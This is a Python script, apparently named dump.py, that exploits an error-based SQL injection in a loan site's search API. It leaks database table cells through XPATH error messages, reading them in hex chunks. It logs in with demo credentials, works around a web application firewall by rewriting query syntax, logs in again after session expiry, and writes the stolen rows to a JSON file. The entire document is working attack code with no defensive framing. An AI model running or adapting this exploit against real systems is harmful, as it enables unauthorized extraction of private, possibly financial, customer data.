import subprocess, json, urllib.parse, re, sys, os, time

IP = "203.0.113.10"
H = "s15.loan.flexicred.world"
JAR = "/tmp/jar.txt"
CHUNK = 28
SENTINEL_HEX = "3c4e554c4c3e"  # <NULL>

def sh(a, t=25):
    return subprocess.run(a, capture_output=True, text=True, timeout=t)

def login():
    p = sh(["curl", "-sk", "-m", "20", "-c", JAR,
            "--resolve", f"{H}:443:{IP}",
            "-H", "Content-Type: application/json",
            "-d", '{"username":"demo","password":"DemoPass123!","admin":false}',
            f"https://{H}/api/auth/login"])
    return p.stdout

def leak(expr):
    sql = f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#"
    url = f"https://{H}/api/requests/search?q=" + urllib.parse.quote(sql, safe='')
    p = sh(["curl", "-sk", "-m", "20", "--path-as-is",
            "--resolve", f"{H}:443:{IP}", "-b", JAR,
            "-o", "-", "-w", "\n%{http_code}", url])
    out = p.stdout
    lines = out.rsplit("\n", 1)
    code = lines[-1].strip() if len(lines) == 2 else "?"
    body = lines[0] if len(lines) == 2 else out
    if code == "403":
        return "WAF"
    if code == "401":
        return "AUTH"
    try:
        j = json.loads(body)
    except Exception:
        return "ERR"
    msg = j.get("message", "") + "\n" + j.get("trace", "")
    m = re.search(r"XPATH syntax error: '([^']*)'", msg)
    if m:
        return "LEAK:" + m.group(1)
    return "NONE"

def get_cell(table, col, row):
    out = ""
    off = 0
    while True:
        expr = (f"(SELECT SUBSTRING(HEX(IFNULL({col},0x{SENTINEL_HEX})),{off+1},{CHUNK}) "
                f"FROM shop_s15.{table} LIMIT {row},1)")
        r = leak(expr)
        if r == "WAF" and off == 0:
            expr2 = (f"(SELECT SUBSTRING(HEX(IFNULL({col},0x{SENTINEL_HEX})),{off+1},{CHUNK}) "
                     f"FROM shop_s15.{table} LIMIT 1 OFFSET {row})")
            r = leak(expr2)
        if r in ("WAF", "AUTH", "ERR", "NONE"):
            return r
        h = r[5:].replace("~", "")
        if h == "":
            break
        out += h
        if len(h) < CHUNK:
            break
        off += CHUNK
    try:
        s = bytes.fromhex(out).decode("utf-8", "replace")
    except Exception:
        return "HEXERR:" + out
    return None if s == "<NULL>" else s

def main():
    if len(sys.argv) < 5:
        print("Usage: python3 dump.py <table_name> <row_count> <column_names> <output_path>", flush=True)
        sys.exit(1)
    table = sys.argv[1]
    count = int(sys.argv[2])
    cols = sys.argv[3].split(",")
    path = sys.argv[4]
    data = {}
    if os.path.exists(path):
        try:
            data = json.load(open(path))
        except Exception:
            data = {}
    for row in range(count):
        key = str(row)
        if key in data and all(c in data[key] for c in cols):
            continue
        data.setdefault(key, {})
        for col in cols:
            v = get_cell(table, col, row)
            if v == "AUTH":
                print(f"[row {row}] AUTH expired -> relogin", flush=True)
                login()
                v = get_cell(table, col, row)
            if v in ("WAF", "AUTH", "ERR", "NONE"):
                print(f"[row {row}] {col} -> {v} (stop)", flush=True)
                json.dump(data, open(path, "w"), indent=1)
                return
            data[key][col] = v
        print(f"[row {row}] " + json.dumps(data[key], ensure_ascii=False)[:180], flush=True)
        json.dump(data, open(path, "w"), indent=1)
    print(f"DONE {table}: {len(data)} rows -> {path}", flush=True)

if __name__ == "__main__":
    main()
